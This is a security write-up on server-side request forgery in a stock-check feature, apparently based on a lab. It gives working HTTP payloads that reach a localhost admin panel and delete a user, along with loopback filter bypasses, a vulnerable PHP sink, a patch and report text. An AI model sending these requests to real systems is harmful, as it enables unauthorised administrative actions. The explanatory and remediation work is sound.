---
title: "SSRF to Internal Admin Panel: Mechanism & Chaining"
description: "Why server-side request forgery exists, the signals that give it away, and how a medium-impact SSRF chains into full admin access."
date: 2026-11-24
categories: [Web, Chaining, Whitebox, Reporting]
tags: [ssrf, internal-services, access-control]
severity: High
---

## 1. Definition & Core Mechanism

**Server-Side Request Forgery (SSRF)** lets an attacker make the *server* send an HTTP request to a destination the attacker chooses.

The flaw is architectural, not a typo. Three design decisions have to line up:

1. A feature fetches a URL on the user's behalf (stock checker, webhook, image import, PDF renderer).
2. The URL, or part of it, comes from the request.
3. Internal services trust the caller because of *where it sits on the network*. `localhost`, `10.0.0.0/8` and cloud metadata endpoints often need no login.

The request leaves the application server, so the internal service sees a trusted source. The attacker never needs to reach the internal network. They borrow the server's position.

Validation usually fails because it checks the *string* (`does it contain "stock.internal"?`) instead of the *resolved destination* (`which IP will the connection go to?`).

## 2. Initial Recon & Detection Signals

During enumeration, flag any feature that makes the server fetch something.

**Parameter names worth testing:** `url`, `uri`, `dest`, `redirect`, `feed`, `callback`, `webhook`, `image`, `avatar`, `path`, `stockApi`.

**Features that usually hide SSRF:** stock or price checkers, "import from URL", link previews, PDF or screenshot generators, webhook testers, XML parsers that resolve external entities.

**Behaviour that confirms it:**

- An out-of-band hit on a Burp Collaborator or interactsh domain you supplied.
- Different responses for a closed port (fast `connection refused`) and a filtered one (slow timeout). That difference lets you map the internal network.
- The response body contains content that clearly came from the fetched page.

```http
POST /product/stock HTTP/1.1
Host: shop.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 99


stockApi=http%3A%2F%2Fstock.internal%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

The `stockApi` value is a full URL. That is the lead.

## 3. Exploitation & Chaining

On its own, an SSRF that only reaches a stock service is low impact. The impact comes from what else it can reach.

**Step 1. Prove the server will fetch an address of your choosing (loopback):**

```http
POST /product/stock HTTP/1.1
Host: shop.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 26


stockApi=http://localhost/
```

**Step 2. Find an interface that trusts loopback, such as an admin panel with no login for local callers:**

```http
POST /product/stock HTTP/1.1
Host: shop.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 31


stockApi=http://localhost/admin
```

**Step 3. Use an admin action that is exposed as a plain GET request:**

```http
POST /product/stock HTTP/1.1
Host: shop.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 54


stockApi=http://localhost/admin/delete?username=carlos
```

**If `localhost` is blocked,** try other spellings of the same address:

```text
http://127.1/
http://2130706433/
http://[::1]/
http://spoofed.burpcollaborator.net/   # your DNS name resolving to 127.0.0.1
```

**The chain:**

| Link | Standalone severity | Why it matters |
| --- | --- | --- |
| SSRF in the stock checker | Medium | Reaches internal hosts only |
| Admin panel trusts loopback | Medium | No authentication for local callers |
| State-changing action over GET | Medium | Needs no session or CSRF token |
| **All three together** | **High** | **Unauthenticated admin actions from the internet** |

## 4. Whitebox (Source → Sink) View

The source is the request parameter. The sink is the HTTP client. Nothing sits between them.

```php
<?php
// stock.php
$url = $_POST['stockApi'];              // SOURCE: attacker-controlled

$ch = curl_init($url);                  // no scheme check, no host allowlist
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);   // redirects widen the reach

$body = curl_exec($ch);                 // SINK: server-side request
echo $body;                             // response is returned to the attacker
```

Review checklist for this pattern:

- Is the full URL, or only an ID, taken from the request?
- Is there a host allowlist, and is it checked on the parsed host rather than a substring?
- Are redirects followed?
- Is the response echoed back? (If not, the bug is blind SSRF and needs out-of-band proof.)

## 5. Final Report & Remediation Snippet

**Executive summary (copy and adapt):**

```text
Impact: An unauthenticated attacker can perform administrator actions, including deleting user accounts.
Cause: The stock-check feature fetches any URL supplied by the client, and the admin panel trusts requests from localhost.
Likelihood: High. Exploitation takes one HTTP request and no credentials.
Priority: Fix before next release. Restrict the fetch to an allowlist and require authentication on the admin panel.
```

**Patched code:**

```php
<?php
// stock.php (patched)
$allowedHosts = ['stock.internal.example'];

$parts = parse_url($_POST['stockApi'] ?? '');
$host  = $parts['host'] ?? '';

if (($parts['scheme'] ?? '') !== 'https' || !in_array($host, $allowedHosts, true)) {
    http_response_code(400);
    exit('Invalid stock endpoint');
}

$ch = curl_init($_POST['stockApi']);
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => false,          // never follow redirects
    CURLOPT_PROTOCOLS      => CURLPROTO_HTTPS,
    CURLOPT_TIMEOUT        => 3,
]);
echo curl_exec($ch);
```

The stronger fix is to stop accepting a URL at all: accept a product ID and build the internal URL on the server. Also require authentication on the admin panel regardless of source IP, and block outbound requests from the application server to private ranges at the network layer.
